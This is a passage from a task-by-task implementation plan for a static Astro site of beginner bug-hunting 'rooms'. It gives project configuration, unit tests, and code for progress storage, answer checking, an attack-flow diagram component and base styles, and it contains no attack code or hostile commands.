# Phase 1 — Platform + Pilot Rooms Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Build the Astro course site with its reusable interactive pieces and two finished
beginner rooms (Open Redirect, Cross-Site Scripting).

**Architecture:** Static Astro site. Rooms are MDX files in one content collection validated
by a Zod schema. Interactivity is three small React islands (`AttackFlow`, `Question`,
`ProgressBar`) that share progress through `src/lib/progress.ts` (localStorage + a window
event). Pure logic lives in `src/lib/*.ts` and is unit tested with Vitest; one Playwright
suite checks the real built site.

**Tech Stack:** Astro 7, @astrojs/mdx 8, @astrojs/react 7, React 19, TypeScript 6,
Vitest 5 + jsdom, Playwright 1.65. Versions checked with `npm view` on 2026-11-27; Astro
APIs (content collections, `glob()` + `generateId`, `render()`, client directives in MDX,
Playwright `webServer`) verified against current Astro docs via Context7.

Spec: `docs/superpowers/specs/2026-11-27-bug-hunting-course-design.md`

## Global Constraints

- Project root: `<project root>\` — every path below is relative to it.
- Node 22 (installed: v22.20.0). Package manager: npm.
- TypeScript must be `^6` — `@astrojs/check` peers on `^5.0.0 || ^6.0.0`, so do **not** install TypeScript 7.
- No CSS framework. Plain CSS custom properties in `src/styles/global.css` + scoped/component CSS.
- React is only used for islands, hydrated with `client:visible` (or `client:load` for the room progress bar).
- All room text is original, plain-language writing for total beginners. No passages, figures or code listings copied from the book.
- Every room credits the book and chapter and links each retold case to its public report. Book URL: `https://nostarch.com/bughunting/`.
- Every internal link goes through `url()` from `src/lib/site.ts` (keeps a future GitHub Pages `base` working).
- localStorage access is always wrapped in `try/catch`; the site must work with storage blocked.
- Pages must not scroll horizontally at 375px width.
- **Git:** this folder is not a git repository and the user's standing rule is *never commit unless asked*. Each task ends with a **Checkpoint** step: run it only if the user has asked for commits; otherwise skip it.

## File Map

| File | Responsibility |
|---|---|
| `package.json`, `astro.config.mjs`, `tsconfig.json`, `vitest.config.ts`, `playwright.config.ts`, `.gitignore` | Tooling |
| `src/lib/site.ts` | Site name, book metadata, `url()` helper |
| `src/lib/tracks.ts` | Track ids, labels, blurbs (single source for schema + home page) |
| `src/lib/progress.ts` | Solved-question storage + change events |
| `src/lib/answers.ts` | `normalizeAnswer`, `isCorrect` |
| `src/lib/flow.ts` | AttackFlow types, `clampStep`, `validateFlow` |
| `src/lib/rooms.ts` | `getRooms()` — collection sorted by `order` |
| `src/content.config.ts` | `rooms` collection + schema |
| `src/components/AttackFlow.tsx` + `.css` | Step-through attack diagram island |
| `src/components/Question.tsx` + `.css` | Answer box island |
| `src/components/ProgressBar.tsx` + `.css` | Room progress bar / home badge island |
| `src/components/Task.astro` | Numbered collapsible task section |
| `src/components/RoomCard.astro` | Home page room card |
| `src/layouts/BaseLayout.astro` | HTML shell, header, theme toggle, footer credit |
| `src/layouts/RoomLayout.astro` | Room header, progress, sources, prev/next |
| `src/pages/index.astro` | Home page |
| `src/pages/rooms/[slug].astro` | Room route |
| `src/content/rooms/02-open-redirect.mdx`, `07-xss.mdx` | Pilot rooms |
| `src/styles/global.css` | Design tokens, base styles, shared chips |
| `public/favicon.svg` | Icon |
| `tests/unit/*.test.ts` | Vitest |
| `tests/e2e/site.spec.ts` | Playwright |
| `README.md`, `LICENSE`, `LICENSE-CONTENT` | Open-source readiness |

---

### Task 1: Scaffold the Astro project

**Files:**
- Create: `package.json`, `astro.config.mjs`, `tsconfig.json`, `vitest.config.ts`, `.gitignore`, `src/pages/index.astro`, `public/favicon.svg`

**Interfaces:**
- Produces: npm scripts `dev`, `build`, `preview`, `check`, `test`, `test:e2e`; Vitest runs `tests/unit/**/*.test.ts` in jsdom.

- [ ] **Step 1: Create `package.json`**

```json
{
  "name": "bug-hunting-rooms",
  "private": true,
  "type": "module",
  "version": "0.1.0",
  "scripts": {
    "dev": "astro dev",
    "build": "astro build",
    "preview": "astro preview",
    "check": "astro check",
    "test": "vitest run",
    "test:e2e": "playwright test"
  },
  "dependencies": {
    "@astrojs/mdx": "^8.1.6",
    "@astrojs/react": "^7.1.9",
    "astro": "^7.4.13",
    "react": "^19.3.1",
    "react-dom": "^19.3.1"
  },
  "devDependencies": {
    "@astrojs/check": "^0.9.12",
    "@playwright/test": "^1.65.1",
    "@types/react": "^19.3.3",
    "@types/react-dom": "^19.3.0",
    "jsdom": "^31.0.1",
    "typescript": "^6.0.3",
    "vitest": "^5.1.2"
  }
}
```

- [ ] **Step 2: Create `astro.config.mjs`**

```js
import { defineConfig } from 'astro/config';
import mdx from '@astrojs/mdx';
import react from '@astrojs/react';

export default defineConfig({
  integrations: [mdx(), react()],
});
```

- [ ] **Step 3: Create `tsconfig.json`**

```json
{
  "extends": "astro/tsconfigs/strict",
  "include": [".astro/types.d.ts", "**/*"],
  "exclude": ["dist"],
  "compilerOptions": {
    "jsx": "react-jsx",
    "jsxImportSource": "react"
  }
}
```

- [ ] **Step 4: Create `vitest.config.ts`**

Plain Vitest config — the unit tests only cover pure TS in `src/lib`, so they don't need Astro's Vite config.

```ts
import { defineConfig } from 'vitest/config';

export default defineConfig({
  test: {
    environment: 'jsdom',
    include: ['tests/unit/**/*.test.ts'],
  },
});
```

- [ ] **Step 5: Create `.gitignore`**

```
node_modules/
dist/
.astro/
test-results/
playwright-report/
lh-*.json
```

- [ ] **Step 6: Create placeholder `src/pages/index.astro` and `public/favicon.svg`**

`src/pages/index.astro` (replaced in Task 9):

```astro
---
---
<html lang="en"><head><meta charset="utf-8" /><title>Bug Hunting Rooms</title></head>
<body><h1>Bug Hunting Rooms</h1></body></html>
```

`public/favicon.svg`:

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 32 32"><rect width="32" height="32" rx="7" fill="#0b1220"/><circle cx="16" cy="17" r="7" fill="none" stroke="#3ddc97" stroke-width="2.5"/><path d="M16 4v6M16 24v4M4 17h5M23 17h5" stroke="#3ddc97" stroke-width="2.5" stroke-linecap="round"/></svg>
```

- [ ] **Step 7: Install and build**

Run: `npm install`
Expected: completes; `oxc-transform-react` is installed automatically as a peer of `@astrojs/react`.

Run: `npx playwright install chromium`
Expected: Chromium downloaded.

Run: `npm run build`
Expected: `1 page(s) built`, and `dist/index.html` exists.

- [ ] **Step 8: Checkpoint** (only if the user asked for commits)

```bash
git init && git add -A && git commit -m "chore: scaffold Astro project"
```

---

### Task 2: Progress storage (`progress.ts`)

**Files:**
- Create: `src/lib/progress.ts`
- Test: `tests/unit/progress.test.ts`

**Interfaces:**
- Produces:
  - `STORAGE_KEY = 'bhr-progress-v1'`, `EVENT = 'progress-change'`
  - `getSolved(room: string): string[]`
  - `markSolved(room: string, id: string): void` — no-op if already solved; dispatches `EVENT` on `window`
  - `subscribe(fn: () => void): () => void` — listens to `EVENT` and the cross-tab `storage` event; returns unsubscribe

- [ ] **Step 1: Write the failing test** — `tests/unit/progress.test.ts`

```ts
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

// Fresh module per test so the in-memory fallback starts empty.
async function load() {
  vi.resetModules();
  return import('../../src/lib/progress');
}

beforeEach(() => localStorage.clear());
afterEach(() => vi.restoreAllMocks());

describe('progress', () => {
  it('starts empty', async () => {
    const p = await load();
    expect(p.getSolved('xss')).toEqual([]);
  });

  it('saves solved ids per room, without duplicates', async () => {
    const p = await load();
    p.markSolved('xss', 'q1');
    p.markSolved('xss', 'q1');
    p.markSolved('open-redirect', 'q2');
    expect(p.getSolved('xss')).toEqual(['q1']);
    expect(JSON.parse(localStorage.getItem(p.STORAGE_KEY)!)).toEqual({
      xss: ['q1'],
      'open-redirect': ['q2'],
    });
  });

  it('keeps working in memory when storage is blocked', async () => {
    vi.spyOn(Storage.prototype, 'getItem').mockImplementation(() => {
      throw new Error('blocked');
    });
    vi.spyOn(Storage.prototype, 'setItem').mockImplementation(() => {
      throw new Error('blocked');
    });
    const p = await load();
    expect(() => p.markSolved('xss', 'q1')).not.toThrow();
    expect(p.getSolved('xss')).toEqual(['q1']);
  });

  it('ignores corrupt stored data', async () => {
    localStorage.setItem('bhr-progress-v1', '{not json');
    const p = await load();
    expect(p.getSolved('xss')).toEqual([]);
  });

  it('notifies subscribers until they unsubscribe', async () => {
    const p = await load();
    const fn = vi.fn();
    const off = p.subscribe(fn);
    p.markSolved('xss', 'q1');
    off();
    p.markSolved('xss', 'q2');
    expect(fn).toHaveBeenCalledTimes(1);
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run tests/unit/progress.test.ts`
Expected: FAIL — `Failed to resolve import "../../src/lib/progress"`.

- [ ] **Step 3: Implement** — `src/lib/progress.ts`

```ts
export const STORAGE_KEY = 'bhr-progress-v1';
export const EVENT = 'progress-change';

export type Progress = Record<string, string[]>;

// Used when localStorage is blocked (private mode, disabled site data).
let memory: Progress = {};

function read(): Progress {
  try {
    const raw = window.localStorage.getItem(STORAGE_KEY);
    if (raw) return JSON.parse(raw) as Progress;
  } catch {
    // Blocked or corrupt storage: fall back to the in-memory copy.
  }
  return memory;
}

function write(next: Progress): void {
  memory = next;
  try {
    window.localStorage.setItem(STORAGE_KEY, JSON.stringify(next));
  } catch {
    // Blocked storage: the in-memory copy keeps this session working.
  }
}

export function getSolved(room: string): string[] {
  return read()[room] ?? [];
}

export function markSolved(room: string, id: string): void {
  const all = read();
  const solved = all[room] ?? [];
  if (solved.includes(id)) return;
  write({ ...all, [room]: [...solved, id] });
  window.dispatchEvent(new CustomEvent(EVENT, { detail: { room } }));
}

export function subscribe(fn: () => void): () => void {
  window.addEventListener(EVENT, fn);
  window.addEventListener('storage', fn);
  return () => {
    window.removeEventListener(EVENT, fn);
    window.removeEventListener('storage', fn);
  };
}
```

- [ ] **Step 4: Run test to verify it passes**

Run: `npx vitest run tests/unit/progress.test.ts`
Expected: 5 passed.

- [ ] **Step 5: Checkpoint** (only if the user asked for commits)

```bash
git add src/lib/progress.ts tests/unit/progress.test.ts && git commit -m "feat: progress storage with blocked-storage fallback"
```

---

### Task 3: Answer checking + `Question` island

**Files:**
- Create: `src/lib/answers.ts`, `src/components/Question.tsx`, `src/components/Question.css`
- Test: `tests/unit/answers.test.ts`

**Interfaces:**
- Consumes: `getSolved`, `markSolved` from `src/lib/progress.ts`
- Produces:
  - `normalizeAnswer(s: string): string`
  - `isCorrect(input: string, answer: string | string[]): boolean`
  - `<Question id room prompt answer hint? />` — default export; renders `<form data-question={id}>`; success text is exactly `Correct ✓`

- [ ] **Step 1: Write the failing test** — `tests/unit/answers.test.ts`

```ts
import { describe, expect, it } from 'vitest';
import { isCorrect, normalizeAnswer } from '../../src/lib/answers';

describe('normalizeAnswer', () => {
  it('trims, lowercases and collapses spaces', () => {
    expect(normalizeAnswer('  Http   Only ')).toBe('http only');
  });
  it('strips matching surrounding quotes', () => {
    expect(normalizeAnswer('"Location"')).toBe('location');
    expect(normalizeAnswer("'302'")).toBe('302');
  });
  it('keeps a lone quote character', () => {
    expect(normalizeAnswer("'")).toBe("'");
  });
});

describe('isCorrect', () => {
  it('accepts any listed answer, ignoring case', () => {
    expect(isCorrect('stored', ['stored', 'persistent'])).toBe(true);
    expect(isCorrect('Persistent', ['stored', 'persistent'])).toBe(true);
  });
  it('accepts a single string answer', () => {
    expect(isCorrect(' location ', 'Location')).toBe(true);
  });
  it('rejects wrong and empty input', () => {
    expect(isCorrect('reflected', 'stored')).toBe(false);
    expect(isCorrect('   ', '')).toBe(false);
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run tests/unit/answers.test.ts`
Expected: FAIL — cannot resolve `../../src/lib/answers`.

- [ ] **Step 3: Implement** — `src/lib/answers.ts`

```ts
export function normalizeAnswer(s: string): string {
  let t = s.trim().toLowerCase().replace(/\s+/g, ' ');
  if (t.length >= 2 && /^(['"`]).*\1$/.test(t)) t = t.slice(1, -1).trim();
  return t;
}

export function isCorrect(input: string, answer: string | string[]): boolean {
  const got = normalizeAnswer(input);
  if (got === '') return false;
  const accepted = (Array.isArray(answer) ? answer : [answer]).map(normalizeAnswer);
  return accepted.includes(got);
}
```

- [ ] **Step 4: Run test to verify it passes**

Run: `npx vitest run tests/unit/answers.test.ts`
Expected: 6 passed.

- [ ] **Step 5: Create `src/components/Question.tsx`**

```tsx
import { useEffect, useId, useState, type FormEvent } from 'react';
import { isCorrect } from '../lib/answers';
import { getSolved, markSolved } from '../lib/progress';
import './Question.css';

type Status = 'idle' | 'wrong' | 'solved' | 'revealed';

interface Props {
  id: string;
  room: string;
  prompt: string;
  answer: string | string[];
  hint?: string;
}

export default function Question({ id, room, prompt, answer, hint }: Props) {
  const inputId = useId();
  const [value, setValue] = useState('');
  const [status, setStatus] = useState<Status>('idle');
  const [showHint, setShowHint] = useState(false);
  const [attempt, setAttempt] = useState(0);
  const shown = Array.isArray(answer) ? answer[0] : answer;
  const locked = status === 'solved' || status === 'revealed';

  useEffect(() => {
    if (getSolved(room).includes(id)) {
      setStatus('solved');
      setValue(shown);
    }
  }, [room, id, shown]);

  function submit(e: FormEvent) {
    e.preventDefault();
    if (isCorrect(value, answer)) {
      markSolved(room, id);
      setStatus('solved');
    } else {
      setStatus('wrong');
      setAttempt((n) => n + 1);
    }
  }

  return (
    <form className={`question is-${status}`} onSubmit={submit} data-question={id}>
      <label htmlFor={inputId} className="question-prompt">
        {prompt}
      </label>
      <div className="question-row">
        <input
          id={inputId}
          type="text"
          value={value}
          onChange={(e) => setValue(e.target.value)}
          disabled={locked}
          autoComplete="off"
          spellCheck={false}
          placeholder="Your answer"
        />
        <button type="submit" disabled={locked || value.trim() === ''}>
          Submit
        </button>
      </div>
      <div aria-live="polite">
        {status === 'solved' && <p className="question-feedback ok">Correct ✓</p>}
        {status === 'wrong' && (
          <p key={attempt} className="question-feedback bad">
            Not quite — try again.
          </p>
        )}
        {status === 'revealed' && (
          <p className="question-feedback">
            Answer: <code>{shown}</code>
          </p>
        )}
      </div>
      {!locked && (
        <div className="question-tools">
          {hint && (
            <button type="button" className="link-button" onClick={() => setShowHint(true)} disabled={showHint}>
              Hint
            </button>
          )}
          <button type="button" className="link-button" onClick={() => setStatus('revealed')}>
            Reveal answer
          </button>
        </div>
      )}
      {showHint && hint && !locked && <p className="question-hint">Hint: {hint}</p>}
    </form>
  );
}
```

- [ ] **Step 6: Create `src/components/Question.css`**

```css
.question {
  border: 1px solid var(--line);
  border-left: 4px solid var(--line);
  border-radius: var(--radius);
  background: var(--panel);
  padding: 1rem;
  margin: 1rem 0;
}
.question.is-solved { border-left-color: var(--accent); }
.question.is-wrong { border-left-color: var(--danger); }
.question-prompt { display: block; font-weight: 600; margin-bottom: 0.6rem; }
.question-row { display: flex; gap: 0.5rem; flex-wrap: wrap; }
.question-row input {
  flex: 1 1 12rem;
  min-width: 0;
  font: inherit;
  font-family: var(--font-mono);
  padding: 0.55rem 0.7rem;
  border-radius: 8px;
  border: 1px solid var(--line);
  background: var(--bg);
  color: var(--text);
}
.question-row input:focus-visible { outline: 2px solid var(--accent); outline-offset: 1px; }
.question-feedback { margin: 0.6rem 0 0; font-weight: 600; }
.question-feedback.ok { color: var(--accent); }
.question-feedback.bad { color: var(--danger); animation: question-shake 0.3s; }
.question-tools { display: flex; gap: 1rem; margin-top: 0.5rem; }
.question-hint { margin: 0.5rem 0 0; color: var(--muted); }
@keyframes question-shake {
  25% { transform: translateX(-4px); }
  75% { transform: translateX(4px); }
}
@media (prefers-reduced-motion: reduce) {
  .question-feedback.bad { animation: none; }
}
```

- [ ] **Step 7: Checkpoint** (only if the user asked for commits)

```bash
git add src/lib/answers.ts src/components/Question.* tests/unit/answers.test.ts && git commit -m "feat: answer checking and Question island"
```

The component itself is exercised end to end in Task 10.

---

### Task 4: Flow logic + `AttackFlow` island

**Files:**
- Create: `src/lib/flow.ts`, `src/components/AttackFlow.tsx`, `src/components/AttackFlow.css`
- Test: `tests/unit/flow.test.ts`

**Interfaces:**
- Produces:
  - `type ActorKind = 'attacker' | 'victim' | 'browser' | 'server' | 'internal'`
  - `interface Actor { id: string; label: string; kind: ActorKind }`
  - `interface FlowStep { from: string; to: string; label: string; caption: string; detail?: string }`
  - `clampStep(step: number, count: number): number` — result in `0..count`; `0` means "nothing drawn yet"
  - `validateFlow(actors: Actor[], steps: FlowStep[]): void` — throws `AttackFlow: step N uses unknown actor "x"`
  - `<AttackFlow title actors steps />` — default export; root `.flow`; counter text `"{step} / {steps.length}"`; buttons named `← Back`, `Next →`, `Restart`

- [ ] **Step 1: Write the failing test** — `tests/unit/flow.test.ts`

```ts
import { describe, expect, it } from 'vitest';
import { clampStep, validateFlow, type Actor } from '../../src/lib/flow';

const actors: Actor[] = [
  { id: 'a', label: 'Attacker', kind: 'attacker' },
  { id: 's', label: 'Server', kind: 'server' },
];

describe('clampStep', () => {
  it('keeps steps inside 0..count', () => {
    expect(clampStep(-1, 5)).toBe(0);
    expect(clampStep(3, 5)).toBe(3);
    expect(clampStep(6, 5)).toBe(5);
  });
  it('handles a flow with no steps', () => {
    expect(clampStep(1, 0)).toBe(0);
  });
});

describe('validateFlow', () => {
  it('accepts steps between known actors, including self-steps', () => {
    expect(() =>
      validateFlow(actors, [
        { from: 'a', to: 's', label: 'x', caption: 'x' },
        { from: 's', to: 's', label: 'x', caption: 'x' },
      ]),
    ).not.toThrow();
  });
  it('names the step and actor that is wrong', () => {
    expect(() =>
      validateFlow(actors, [
        { from: 'a', to: 's', label: 'x', caption: 'x' },
        { from: 'a', to: 'victim', label: 'x', caption: 'x' },
      ]),
    ).toThrow('AttackFlow: step 2 uses unknown actor "victim"');
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run tests/unit/flow.test.ts`
Expected: FAIL — cannot resolve `../../src/lib/flow`.

- [ ] **Step 3: Implement** — `src/lib/flow.ts`

```ts
export type ActorKind = 'attacker' | 'victim' | 'browser' | 'server' | 'internal';

export interface Actor {
  id: string;
  label: string;
  kind: ActorKind;
}

export interface FlowStep {
  from: string;
  to: string;
  label: string;
  caption: string;
  detail?: string;
}

export function clampStep(step: number, count: number): number {
  return Math.min(Math.max(step, 0), count);
}

export function validateFlow(actors: Actor[], steps: FlowStep[]): void {
  const ids = new Set(actors.map((a) => a.id));
  steps.forEach((s, i) => {
    for (const end of [s.from, s.to]) {
      if (!ids.has(end)) throw new Error(`AttackFlow: step ${i + 1} uses unknown actor "${end}"`);
    }
  });
}
```

- [ ] **Step 4: Run test to verify it passes**

Run: `npx vitest run tests/unit/flow.test.ts`
Expected: 4 passed.

- [ ] **Step 5: Create `src/components/AttackFlow.tsx`**

`validateFlow` runs during server rendering, so a typo in a room's actor ids fails `npm run build`.

```tsx
import { useId, useState, type KeyboardEvent } from 'react';
import { clampStep, validateFlow, type Actor, type FlowStep } from '../lib/flow';
import './AttackFlow.css';

const COL = 170; // width of one actor column
const TOP = 72; // first arrow row starts below the actor boxes
const ROW = 54; // vertical space per step
const LOOP = 34; // width of a self-step loop

interface Props {
  title: string;
  actors: Actor[];
  steps: FlowStep[];
}

export default function AttackFlow({ title, actors, steps }: Props) {
  validateFlow(actors, steps);
  const uid = useId().replace(/[^a-zA-Z0-9_-]/g, '');
  const [step, setStep] = useState(0);
  const go = (n: number) => setStep(clampStep(n, steps.length));

  const x = (id: string) => actors.findIndex((a) => a.id === id) * COL + COL / 2;
  const width = Math.max(actors.length, 1) * COL;
  const height = TOP + steps.length * ROW + 16;
  const current = step > 0 ? steps[step - 1] : undefined;

  function onKey(e: KeyboardEvent) {
    if (e.key === 'ArrowRight') {
      e.preventDefault();
      go(step + 1);
    } else if (e.key === 'ArrowLeft') {
      e.preventDefault();
      go(step - 1);
    }
  }

  return (
    <div
      className="flow"
      role="group"
      tabIndex={0}
      onKeyDown={onKey}
      aria-label={`${title}. Use the Next and Back buttons or the arrow keys to step through.`}
    >
      <div className="flow-scroll">
        <svg viewBox={`0 0 ${width} ${height}`} role="img" aria-label={title}>
          <defs>
            <marker id={`${uid}-m`} viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse">
              <path className="flow-marker" d="M0,0 L10,5 L0,10 z" />
            </marker>
            <marker id={`${uid}-c`} viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse">
              <path className="flow-marker is-current" d="M0,0 L10,5 L0,10 z" />
            </marker>
          </defs>

          {actors.map((a, i) => (
            <g key={a.id}>
              <line className="flow-lifeline" x1={i * COL + COL / 2} y1={50} x2={i * COL + COL / 2} y2={height - 6} />
              <rect className={`flow-actor kind-${a.kind}`} x={i * COL + 10} y={8} width={COL - 20} height={42} rx={9} />
              <text className="flow-actor-label" x={i * COL + COL / 2} y={29}>
                {a.label}
              </text>
            </g>
          ))}

          {steps.slice(0, step).map((s, i) => {
            const y = TOP + i * ROW + ROW / 2;
            const isCurrent = i === step - 1;
            const marker = `url(#${uid}-${isCurrent ? 'c' : 'm'})`;
            const x1 = x(s.from);
            const x2 = x(s.to);
            const self = s.from === s.to;
            const dir = x2 >= x1 ? 1 : -1;
            return (
              <g key={i} className={`flow-step${isCurrent ? ' is-current' : ''}`}>
                {self ? (
                  <path
                    className="flow-arrow"
                    pathLength={1}
                    d={`M${x1},${y - 8} h${LOOP} v18 h${-LOOP + 6}`}
                    markerEnd={marker}
                  />
                ) : (
                  <line
                    className="flow-arrow"
                    pathLength={1}
                    x1={x1 + dir * 4}
                    y1={y}
                    x2={x2 - dir * 6}
                    y2={y}
                    markerEnd={marker}
                  />
                )}
                <text className="flow-arrow-label" x={self ? x1 + LOOP + 8 : (x1 + x2) / 2} y={y - 10} textAnchor={self ? 'start' : 'middle'}>
                  {i + 1}. {s.label}
                </text>
              </g>
            );
          })}
        </svg>
      </div>

      <p className="flow-caption" aria-live="polite">
        {current ? (
          <>
            <strong>Step {step}:</strong> {current.caption}
          </>
        ) : steps.length === 0 ? (
          'No steps'
        ) : (
          'Press Next (or the → key) to watch the attack happen.'
        )}
      </p>
      {current?.detail && (
        <pre className="flow-detail">
          <code>{current.detail}</code>
        </pre>
      )}

      <div className="flow-controls">
        <button type="button" onClick={() => go(step - 1)} disabled={step === 0}>
          ← Back
        </button>
        <span className="flow-count">
          {step} / {steps.length}
        </span>
        <button type="button" className="primary" onClick={() => go(step + 1)} disabled={step === steps.length}>
          Next →
        </button>
        <button type="button" className="link-button" onClick={() => go(0)} disabled={step === 0}>
          Restart
        </button>
      </div>
    </div>
  );
}
```

- [ ] **Step 6: Create `src/components/AttackFlow.css`**

The SVG keeps a 520px minimum width and scrolls *inside* `.flow-scroll` on phones, so labels stay readable and the page itself never scrolls sideways.

```css
.flow {
  border: 1px solid var(--line);
  border-radius: var(--radius);
  background: var(--panel);
  padding: 1rem;
  margin: 1rem 0;
}
.flow:focus-visible { outline: 2px solid var(--accent); outline-offset: 3px; }
.flow-scroll { overflow-x: auto; }
.flow svg { display: block; width: 100%; min-width: 520px; height: auto; }

.flow-actor { fill: var(--panel-2); stroke: var(--line); stroke-width: 2; }
.flow-actor.kind-attacker { stroke: var(--danger); }
.flow-actor.kind-victim,
.flow-actor.kind-browser { stroke: var(--info); }
.flow-actor.kind-server { stroke: var(--accent); }
.flow-actor.kind-internal { stroke: var(--warn); }
.flow-actor-label {
  fill: var(--text);
  font: 600 14px var(--font-sans);
  text-anchor: middle;
  dominant-baseline: middle;
}
.flow-lifeline { stroke: var(--line); stroke-width: 1.5; stroke-dasharray: 4 6; }

.flow-arrow { stroke: var(--muted); stroke-width: 2; fill: none; }
.flow-marker { fill: var(--muted); }
.flow-marker.is-current { fill: var(--accent); }
.flow-arrow-label { fill: var(--muted); font: 13px var(--font-sans); }

.flow-step.is-current .flow-arrow {
  stroke: var(--accent);
  stroke-width: 3;
  stroke-dasharray: 1;
  stroke-dashoffset: 1;
  animation: flow-draw 0.45s ease-out forwards;
}
.flow-step.is-current .flow-arrow-label { fill: var(--text); font-weight: 600; }
@keyframes flow-draw { to { stroke-dashoffset: 0; } }

.flow-caption { min-height: 3em; margin: 0.75rem 0 0; }
.flow-detail {
  margin: 0.5rem 0 0;
  padding: 0.75rem;
  border-radius: 8px;
  background: var(--bg);
  border: 1px solid var(--line);
  overflow-x: auto;
  font-size: 0.85rem;
  white-space: pre;
}
.flow-controls { display: flex; align-items: center; gap: 0.6rem; flex-wrap: wrap; margin-top: 0.75rem; }
.flow-count { font-family: var(--font-mono); color: var(--muted); min-width: 3.5em; text-align: center; }

@media (prefers-reduced-motion: reduce) {
  .flow-step.is-current .flow-arrow { animation: none; stroke-dashoffset: 0; }
}
```

- [ ] **Step 7: Checkpoint** (only if the user asked for commits)

```bash
git add src/lib/flow.ts src/components/AttackFlow.* tests/unit/flow.test.ts && git commit -m "feat: AttackFlow step-through diagram"
```

---

### Task 5: Design tokens, base layout, theme toggle

**Files:**
- Create: `src/styles/global.css`, `src/lib/site.ts`, `src/layouts/BaseLayout.astro`
- Modify: `src/pages/index.astro` (use the layout, until Task 9 replaces it)

**Interfaces:**
- Produces:
  - `SITE_NAME: string`, `BOOK: { title, author, publisher, year, url }`, `url(path: string): string` from `src/lib/site.ts`
  - `<BaseLayout title description>` with a default slot
  - Global classes: `.wrap`, `.chip`, `.chip.diff-easy|diff-medium|diff-hard`, `button.primary`, `.link-button`
  - Theme: `data-theme="light"|"dark"` on `<html>`, saved under localStorage key `bhr-theme`

- [ ] **Step 1: Create `src/lib/site.ts`**

```ts
export const SITE_NAME = 'Bug Hunting Rooms';

export const BOOK = {
  title: 'Real-World Bug Hunting: A Field Guide to Web Hacking',
  author: 'Peter Yaworski',
  publisher: 'No Starch Press',
  year: 2019,
  url: 'https://nostarch.com/bughunting/',
} as const;

/** Prefix an internal path with the configured base, e.g. for GitHub Pages. */
export function url(path: string): string {
  return import.meta.env.BASE_URL.replace(/\/$/, '') + path;
}
```

- [ ] **Step 2: Create `src/styles/global.css`**

```css
:root {
  --bg: #0b1220;
  --panel: #121a2b;
  --panel-2: #1a2438;
  --line: #2a3752;
  --text: #e6edf7;
  --muted: #9fadc4;
  --accent: #3ddc97;
  --accent-ink: #062016;
  --danger: #ff7a7a;
  --info: #6cb4ff;
  --warn: #ffc857;
  --radius: 12px;
  --font-sans: system-ui, -apple-system, 'Segoe UI', Roboto, sans-serif;
  --font-mono: ui-monospace, 'Cascadia Code', Consolas, monospace;
  color-scheme: dark;
}
:root[data-theme='light'] {
  --bg: #f6f8fb;
  --panel: #ffffff;
  --panel-2: #eef2f8;
  --line: #d3dbe8;
  --text: #0f1b2d;
  --muted: #4a5a73;
  --accent: #067547;
  --accent-ink: #ffffff;
  --danger: #b42318;
  --info: #1d5fbf;
  --warn: #8a5a00;
  color-scheme: light;
}

*, *::before, *::after { box-sizing: border-box; }
html { -webkit-text-size-adjust: 100%; }
body {
  margin: 0;
  background: var(--bg);
  color: var(--text);
  font: 17px/1.65 var(--font-sans);
}
.wrap { max-width: 860px; margin: 0 auto; padding: 0 16px; }
main.wrap { padding-top: 1.5rem; padding-bottom: 3rem; }

h1, h2, h3 { line-height: 1.25; }
a { color: var(--accent); text-underline-offset: 3px; }
a:hover { text-decoration-thickness: 2px; }
code, pre { font-family: var(--font-mono); }
:not(pre) > code {
  background: var(--panel-2);
  border: 1px solid var(--line);
  border-radius: 5px;
  padding: 0.05em 0.35em;
  font-size: 0.9em;
  overflow-wrap: anywhere;
}
pre {
  background: var(--panel);
  border: 1px solid var(--line);
  border-radius: 8px;
  padding: 0.8rem;
  overflow-x: auto;
  font-size: 0.88rem;
}
table { border-collapse: collapse; width: 100%; display: block; overflow-x: auto; }
th, td { border: 1px solid var(--line); padding: 0.45rem 0.6rem; text-align: left; vertical-align: top; }
th { background: var(--panel-2); }

button {
  font: inherit;
  font-size: 0.95rem;
  cursor: pointer;
  border-radius: 8px;
  border: 1px solid var(--line);
  background: var(--panel-2);
  color: var(--text);
  padding: 0.5rem 0.9rem;
}
button.primary, form button[type='submit'] { background: var(--accent); color: var(--accent-ink); border-color: var(--accent); font-weight: 600; }
button:disabled { opacity: 0.45; cursor: not-allowed; }
button:focus-visible, a:focus-visible { outline: 2px solid var(--accent); outline-offset: 2px; }
.link-button { background: none; border: none; padding: 0; color: var(--accent); text-decoration: underline; text-underline-offset: 3px; }

.chip {
  display: inline-block;
  font-size: 0.8rem;
  padding: 0.1rem 0.55rem;
  border-radius: 999px;
  border: 1px solid var(--line);
  color: var(--muted);
  text-transform: capitalize;
}
.chip.diff-easy { color: var(--accent); border-color: var(--accent); }
.chip.diff-medium { color: var(--warn); border-color: var(--warn); }
.chip.diff-hard { color: var(--danger); border-color: var(--danger); }

.skip { position: absolute; left: -999px; }
.skip:focus { left: 16px; top: 8px; background: var(--panel); padding: 0.4rem 0.8rem; z-index: 10; }
```

- [ ] **Step 3: Create `src/layouts/BaseLayout.astro`**

```astro
---
import '../styles/global.css';
import { BOOK, SITE_NAME, url } from '../lib/site';

interface Props {
  title: string;
  description: string;
}
const { title, description } = Astro.props;
const fullTitle = title === SITE_NAME ? title : `${title} · ${SITE_NAME}`;
---
<!doctype html>
<html lang="en">
  <head>
    <meta charset="utf-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1" />
    <title>{fullTitle}</title>
    <meta name="description" content={description} />
    <meta property="og:title" content={fullTitle} />
    <meta property="og:description" content={description} />
    <meta property="og:type" content="website" />
    <link rel="icon" href={url('/favicon.svg')} type="image/svg+xml" />
    <script is:inline>
      try {
        const t = localStorage.getItem('bhr-theme');
        if (t === 'light' || t === 'dark') document.documentElement.dataset.theme = t;
      } catch {}
    </script>
  </head>
  <body>
    <a class="skip" href="#main">Skip to content</a>
    <header class="site-header">
      <div class="wrap header-row">
